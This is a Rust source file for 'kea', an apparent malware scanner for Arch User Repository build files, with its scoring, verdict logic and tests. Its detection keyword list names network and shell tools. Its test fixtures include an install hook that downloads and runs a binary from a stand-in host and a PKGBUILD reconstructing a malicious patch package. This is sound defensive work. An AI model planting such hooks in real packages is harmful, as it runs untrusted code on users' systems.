#![forbid(unsafe_code)]

pub mod aur;
pub mod config;
pub mod deep;
pub mod deob;
mod fsx;
pub mod gate;
pub mod guard;
pub mod iocs;
pub mod rules;
pub mod shell;
pub mod sources;
mod sys;
pub mod trust;
pub mod ui;

use rules::{Finding, Kind, Sev};
use std::collections::HashSet;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};
use trust::{Meta, Trust};

const MAX_FILES: usize = 5000;
const MAX_FILE: u64 = 32 << 20;
const MAX_BINARY: u64 = 1 << 20;
const MAX_DEPTH: usize = 8;
const SCAN_SECS: u64 = 30;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Verdict {
    Clean,
    Warn,
    Block,
}

#[derive(Clone, Debug)]
pub struct Report {
    pub name: String,
    pub findings: Vec<Finding>,
    pub trust: Trust,
    pub iocs: Vec<&'static str>,
    pub bad_name: bool,
    pub verdict: Verdict,
}

fn read_up_to(path: &Path, cap: u64) -> Option<(Vec<u8>, bool)> {
    let mut f = std::fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    f.by_ref().take(cap + 1).read_to_end(&mut buf).ok()?;
    let cut = buf.len() as u64 > cap;
    buf.truncate(cap as usize);
    Some((buf, cut))
}

struct Walk {
    files: Vec<(String, PathBuf)>,
    cut: Option<&'static str>,
}

fn walk(root: &Path, dir: &Path, depth: usize, skip: &[&str], w: &mut Walk) {
    if depth > MAX_DEPTH {
        w.cut = Some("folders nested too deep");
        return;
    }
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    let mut entries: Vec<_> = rd.flatten().collect();
    entries.sort_by_key(|e| e.file_name());
    let mut dirs = Vec::new();
    for e in entries {
        let name = e.file_name();
        if name == ".git" {
            continue;
        }
        let path = e.path();
        let Ok(meta) = std::fs::symlink_metadata(&path) else {
            continue;
        };
        if meta.is_dir() {
            if depth == 0 && skip.iter().any(|s| name == *s) {
                continue;
            }
            dirs.push(path);
        } else if meta.is_file() {
            if w.files.len() >= MAX_FILES {
                w.cut = Some("too many files");
                return;
            }
            let rel = path
                .strip_prefix(root)
                .map(|p| p.to_string_lossy().into_owned())
                .unwrap_or_default();
            w.files.push((rel, path));
        }
    }
    for d in dirs {
        walk(root, &d, depth + 1, skip, w);
        if w.cut == Some("too many files") {
            return;
        }
    }
}

fn untracked_build_dirs(dir: &Path) -> Vec<&'static str> {
    if !dir.join(".git").exists() {
        return vec![];
    }
    ["src", "pkg"]
        .into_iter()
        .filter(|d| {
            sys::output("git", ["-C", &dir.to_string_lossy(), "ls-files", "--", d])
                .is_some_and(|o| o.trim().is_empty())
        })
        .collect()
}

pub struct Scan {
    pub findings: Vec<Finding>,
    pub iocs: Vec<&'static str>,
    pub pkgbuild: String,
    pub partial: bool,
}

fn word_tokens(text: &str) -> HashSet<String> {
    text.split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '+' | '@' | '-')))
        .filter(|t| !t.is_empty())
        .map(str::to_string)
        .collect()
}

const DOC_EXT: &[&str] = &[
    "md", "txt", "rst", "json", "xml", "html", "svg", "png", "jpg", "jpeg", "gif", "ico", "pdf",
];
const DOC_NAMES: &[&str] = &[
    "readme",
    "license",
    "copying",
    "notice",
    "authors",
    "changelog",
    "contributing",
    "todo",
    "install",
    "news",
];

pub(crate) fn shell_shaped(text: &str) -> bool {
    text.lines()
        .take(200)
        .filter(|l| !l.trim_start().starts_with('#'))
        .any(|l| {
            (l.contains('|')
                || l.contains("$(")
                || l.contains("&&")
                || l.contains(';')
                || l.contains('`'))
                && l.split(|c: char| !c.is_alphanumeric()).any(|w| {
                    matches!(
                        w,
                        "curl"
                            | "wget"
                            | "bash"
                            | "sh"
                            | "eval"
                            | "base64"
                            | "chmod"
                            | "python"
                            | "python3"
                            | "perl"
                            | "nc"
                    )
                })
        })
}

fn promote(rel: &str, text: &str, referenced: &HashSet<String>) -> bool {
    let base = rel.rsplit('/').next().unwrap_or(rel);
    if base.ends_with(".patch") || base.ends_with(".diff") {
        return false;
    }
    let ext = base.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase());
    if ext.as_deref().is_some_and(|e| DOC_EXT.contains(&e)) {
        return false;
    }
    if referenced.contains(base) {
        return true;
    }
    ext.is_none() && !DOC_NAMES.contains(&base.to_ascii_lowercase().as_str()) && shell_shaped(text)
}

pub fn scan_dir(dir: &Path, name: &str) -> Scan {
    scan_dir_with(dir, name, true)
}

pub fn scan_dir_with(dir: &Path, name: &str, unhide: bool) -> Scan {
    let deadline = Instant::now() + Duration::from_secs(SCAN_SECS);
    scan_dir_until(dir, name, unhide, deadline)
}

pub fn scan_dir_until(dir: &Path, name: &str, unhide: bool, deadline: Instant) -> Scan {
    let mut w = Walk {
        files: Vec::new(),
        cut: None,
    };
    walk(dir, dir, 0, &untracked_build_dirs(dir), &mut w);
    let mut findings = Vec::new();
    let mut iocs = Vec::new();
    let mut pkgbuild = String::new();
    let mut partial = false;
    let referenced = read_up_to(&dir.join("PKGBUILD"), MAX_FILE)
        .map(|(b, _)| word_tokens(&String::from_utf8_lossy(&b)))
        .unwrap_or_default();
    if let Some(why) = w.cut {
        findings.push(rules::gap(
            "truncated",
            "",
            format!("has {why} for kea to read all of them, so only some were checked"),
        ));
    }
    for (rel, path) in w.files {
        if Instant::now() >= deadline {
            partial = true;
            break;
        }
        let Some((mut bytes, mut cut)) = read_up_to(&path, MAX_BINARY) else {
            findings.push(rules::gap(
                "unreadable",
                &rel,
                "couldn't be read, so kea didn't check it",
            ));
            continue;
        };
        if rules::is_elf(&bytes) {
            findings.push(Finding {
                rule: "binary-in-repo",
                sev: Sev::High,
                file: rel.clone(),
                line: 0,
                why:
                    "ships a ready-made program inside the build files, which the AUR doesn't allow"
                        .into(),
                snippet: String::new(),
            });
            continue;
        }
        let mut kind = rules::kind_of(&rel, &bytes[..bytes.len().min(4096)]);
        if kind.is_some() && cut {
            if let Some(full) = read_up_to(&path, MAX_FILE) {
                (bytes, cut) = full;
            }
        }
        let text = String::from_utf8_lossy(&bytes);
        for why in iocs::bad_text(&text) {
            if !iocs.contains(&why) {
                iocs.push(why);
            }
        }
        if kind == Some(Kind::Other) && promote(&rel, &text, &referenced) {
            kind = Some(Kind::Script);
        }
        let Some(kind) = kind else {
            continue;
        };
        if cut && kind != Kind::Other {
            findings.push(rules::gap(
                "truncated",
                &rel,
                "is bigger than kea reads (32 MiB), so only the start was checked",
            ));
        }
        if kind == Kind::Pkgbuild && rel == "PKGBUILD" {
            pkgbuild = text.to_string();
        }
        let found = rules::scan_text(&rel, kind, &text, name);
        let more = if unhide {
            deob::hidden(&rel, kind, &text, name, &found, &mut iocs, deadline)
        } else {
            vec![]
        };
        findings.extend(found);
        findings.extend(more);
    }
    if partial {
        findings.push(rules::gap(
            "partial",
            "",
            "took too long to read, so only part of the build files were checked",
        ));
    }
    Scan {
        findings,
        iocs,
        pkgbuild,
        partial,
    }
}

fn weight(s: Sev) -> u32 {
    match s {
        Sev::Low => 3,
        Sev::Medium => 12,
        Sev::High => 40,
        Sev::Critical => 100,
    }
}

pub fn score(findings: &[Finding]) -> u32 {
    let mut best: Vec<(&str, Sev)> = Vec::new();
    for f in findings {
        match best.iter_mut().find(|(r, _)| *r == f.rule) {
            Some(b) => b.1 = b.1.max(f.sev),
            None => best.push((f.rule, f.sev)),
        }
    }
    best.iter().map(|(_, s)| weight(*s)).sum()
}

pub fn judge(findings: &[Finding], t: &Trust, iocs: &[&str], bad_name: bool) -> Verdict {
    if !iocs.is_empty() || t.bad_user {
        return Verdict::Block;
    }
    let worst = findings.iter().map(|f| f.sev).max();
    let gap = findings.iter().any(|f| rules::COVERAGE.contains(&f.rule));
    let s = score(findings);
    let shaky = t.new || t.unknown;
    let warn = bad_name
        || gap
        || worst >= Some(Sev::High)
        || s >= if shaky { 24 } else { 48 }
        || (shaky && worst >= Some(Sev::Medium))
        || (t.shady_name && (shaky || t.source_mismatch || worst.is_some()))
        || (t.source_mismatch && t.brand_new);
    if warn {
        Verdict::Warn
    } else {
        Verdict::Clean
    }
}

pub fn assess(dir: &Path, name: &str, meta: Option<&Meta>, now: i64) -> Report {
    let scan = scan_dir(dir, name);
    let trust = trust::assess(meta, &scan.pkgbuild, now);
    let bad_name = iocs::bad_name(name);
    let verdict = judge(&scan.findings, &trust, &scan.iocs, bad_name);
    Report {
        name: name.to_string(),
        findings: scan.findings,
        trust,
        iocs: scan.iocs,
        bad_name,
        verdict,
    }
}

pub fn render(r: &Report, all: bool) -> String {
    let mut out = String::new();
    let name = ui::clean(&r.name);
    let head = match r.verdict {
        Verdict::Block => ui::red(&format!("{name} is known malware")),
        Verdict::Warn => ui::yellow(&format!("{name} might be malicious")),
        Verdict::Clean => ui::green(&format!("{name} looks clean")),
    };
    out.push_str(&format!("{} {}\n", ui::bold("kea:"), ui::bold(&head)));
    for why in &r.iocs {
        out.push_str(&format!("   {} {}\n", ui::red("●"), ui::clean(why)));
    }
    if r.bad_name {
        out.push_str(&format!(
            "   {} has the same name as a package that was pulled from the AUR for carrying malware\n",
            ui::red("●")
        ));
    }
    let mut shown: Vec<&Finding> = r
        .findings
        .iter()
        .filter(|f| all || f.sev >= Sev::Medium)
        .collect();
    if shown.is_empty() && r.verdict != Verdict::Clean {
        shown.extend(r.findings.iter().max_by_key(|f| f.sev));
    }
    shown.sort_by(|a, b| {
        b.sev
            .cmp(&a.sev)
            .then(a.file.cmp(&b.file))
            .then(a.line.cmp(&b.line))
    });
    let limit = if all { usize::MAX } else { 8 };
    for f in shown.iter().take(limit) {
        let dot = match f.sev {
            Sev::Critical => ui::red("●"),
            Sev::High => ui::yellow("●"),
            _ => ui::dim("●"),
        };
        let at = if f.line > 0 {
            format!("{}:{}", f.file, f.line)
        } else {
            f.file.clone()
        };
        let at = if at.is_empty() {
            String::new()
        } else {
            format!(" {}", ui::dim(&format!("({})", ui::clean(&at))))
        };
        out.push_str(&format!("   {dot} {}{at}\n", ui::clean(&f.why)));
        if !f.snippet.is_empty() {
            out.push_str(&format!("       {}\n", ui::dim(&ui::clean(&f.snippet))));
        }
    }
    if shown.len() > limit {
        out.push_str(&format!(
            "   {}\n",
            ui::dim(&format!("…and {} more", shown.len() - limit))
        ));
    }
    for n in &r.trust.notes {
        out.push_str(&format!("   {} it {}\n", ui::dim("○"), ui::clean(n)));
    }
    out
}

pub fn add_finding(r: &mut Report, f: Finding) {
    r.findings.push(f);
    r.verdict = judge(&r.findings, &r.trust, &r.iocs, r.bad_name);
}

pub fn now() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs() as i64)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pkg_dir(files: &[(&str, &str)]) -> std::path::PathBuf {
        let d = crate::fsx::test_dir("kea");
        for (n, body) in files {
            std::fs::write(d.join(n), body).unwrap();
        }
        d
    }

    fn established(name: &str) -> Meta {
        Meta {
            name: name.into(),
            maintainer: Some("someone".into()),
            first_submitted: Some(0),
            votes: Some(100),
            popularity: 2.0,
            ..Default::default()
        }
    }

    #[test]
    fn clean_package_is_silent() {
        let d = pkg_dir(&[(
            "PKGBUILD",
            "pkgname=hello\npkgver=1\nsource=(https://example.org/hello-1.tar.gz)\nsha256sums=(SKIP)\nbuild() {\n cd hello-1\n ./configure --prefix=/usr\n make\n}\npackage() {\n cd hello-1\n make DESTDIR=\"$pkgdir\" install\n}\n",
        )]);
        let r = assess(&d, "hello", Some(&established("hello")), 400 * 86400);
        assert_eq!(r.verdict, Verdict::Clean, "{}", render(&r, true));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn install_script_downloader_warns() {
        let d = pkg_dir(&[
            ("PKGBUILD", "pkgname=x\ninstall=x.install\npackage() { :; }\n"),
            ("x.install", "post_install() {\n  curl -s https://cdn.example/update -o /usr/bin/xupd\n  /usr/bin/xupd &\n}\n"),
        ]);
        let r = assess(&d, "x", Some(&established("x")), 400 * 86400);
        assert_eq!(r.verdict, Verdict::Warn);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn chaos_rat_reconstruction_is_blocked() {
        let d = pkg_dir(&[(
            "PKGBUILD",
            "pkgname=firefox-patch-bin\npkgver=1\nurl=https://www.mozilla.org\nsource=(\"patches::git+https://github.com/danikpapas/zenbrowser-patch.git\" \"https://ftp.mozilla.org/pub/firefox/releases/x.tar.xz\")\nsha256sums=(SKIP SKIP)\nprepare() {\n  cd patches\n  bash ./apply.sh\n}\npackage() { :; }\n",
        )]);
        let r = assess(&d, "firefox-patch-bin", None, 0);
        assert_eq!(r.verdict, Verdict::Block);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn shady_new_package_without_iocs_still_warns() {
        let d = pkg_dir(&[(
            "PKGBUILD",
            "pkgname=spotify-premium-bin\npkgver=1\nurl=https://github.com/spotify/x\nsource=(\"git+https://github.com/randomdev/spotify-unlock.git\")\nsha256sums=(SKIP)\npackage() { :; }\n",
        )]);
        let mut m = established("spotify-premium-bin");
        m.first_submitted = Some(1000);
        m.votes = Some(0);
        m.popularity = 0.0;
        m.url = Some("https://github.com/spotify/x".into());
        let r = assess(&d, "spotify-premium-bin", Some(&m), 1000 + 86400);
        assert_eq!(r.verdict, Verdict::Warn, "{}", render(&r, true));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    #[ignore]
    fn corpus() {
        let (Ok(root), Ok(meta)) = (std::env::var("KEA_CORPUS"), std::env::var("KEA_META")) else {
            return;
        };
        let meta: serde_json::Value =
            serde_json::from_slice(&std::fs::read(meta).unwrap()).unwrap();
        let mut rows = Vec::new();
        let mut dirs: Vec<_> = std::fs::read_dir(&root)
            .unwrap()
            .flatten()
            .map(|e| e.path())
            .collect();
        dirs.sort();
        let now = now();
        for d in dirs {
            let base = d.file_name().unwrap().to_string_lossy().into_owned();
            let m = meta.get(&base).map(|v| Meta {
                name: v["name"].as_str().unwrap_or(&base).to_string(),
                maintainer: v["maintainer"].as_str().map(str::to_string),
                submitter: v["submitter"].as_str().map(str::to_string),
                first_submitted: v["first_submitted"].as_i64(),
                votes: v["votes"].as_i64(),
                popularity: v["popularity"].as_f64().unwrap_or(0.0),
                url: v["url"].as_str().map(str::to_string),
                last_modified: v["last_modified"].as_i64(),
            });
            let name = m.as_ref().map_or(base.clone(), |m| m.name.clone());
            let r = assess(&d, &name, m.as_ref(), now);
            let hits: Vec<serde_json::Value> = r
                .findings
                .iter()
                .map(|f| serde_json::json!({"rule": f.rule, "sev": format!("{:?}", f.sev), "file": f.file, "line": f.line, "snip": f.snippet}))
                .collect();
            rows.push(serde_json::json!({"base": base, "verdict": format!("{:?}", r.verdict), "trust": r.trust.notes, "iocs": r.iocs, "hits": hits}));
        }
        let out = std::env::var("KEA_OUT").unwrap_or_else(|_| "/dev/stdout".into());
        std::fs::write(out, serde_json::to_vec(&rows).unwrap()).unwrap();
    }

    #[test]
    #[ignore]
    fn samples() {
        let Ok(root) = std::env::var("KEA_SAMPLES") else {
            return;
        };
        let mut dirs: Vec<_> = std::fs::read_dir(&root)
            .unwrap()
            .flatten()
            .map(|e| e.path())
            .collect();
        dirs.sort();
        for d in dirs {
            let name = d.file_name().unwrap().to_string_lossy().into_owned();
            let m = established(&name);
            let t = trust::assess(Some(&m), "", 400 * 86400);
            let mut row = name.to_string();
            for unhide in [false, true] {
                let s = scan_dir_with(&d, &name, unhide);
                let v = judge(&s.findings, &t, &s.iocs, false);
                row.push_str(&format!(" {v:?}"));
            }
            println!("{row}");
        }
    }

    #[test]
    fn elf_in_repo_warns() {
        let d = pkg_dir(&[("PKGBUILD", "pkgname=y\npackage() { :; }\n")]);
        std::fs::write(d.join("helper"), b"\x7fELF\x02\x01\x01").unwrap();
        let r = assess(&d, "y", Some(&established("y")), 400 * 86400);
        assert_eq!(r.verdict, Verdict::Warn);
        let _ = std::fs::remove_dir_all(&d);
    }
}

#[cfg(test)]
mod bench {
    #[test]
    #[ignore]
    fn deep_bench() {
        let corpus = std::path::PathBuf::from(std::env::var("KEA_CORPUS").unwrap());
        let dest = std::path::PathBuf::from(std::env::var("KEA_DEST").unwrap());
        for name in std::env::var("KEA_PKGS").unwrap().split_whitespace() {
            let d = dest.join(name);
            std::fs::create_dir_all(&d).unwrap();
            let t = std::time::Instant::now();
            let r = crate::sources::check(&corpus.join(name), name, "x86_64", &d);
            let size: u64 = std::fs::read_dir(&d)
                .unwrap()
                .flatten()
                .filter_map(|e| e.metadata().ok())
                .map(|m| m.len())
                .sum();
            println!(
                "{name}: {:.2}s {} MiB files={} partial={} iocs={:?}",
                t.elapsed().as_secs_f64(),
                size >> 20,
                r.files,
                r.partial,
                r.iocs
            );
            for f in &r.findings {
                println!("   {:?} {} {} {}", f.sev, f.rule, f.file, f.why);
            }
        }
    }
}
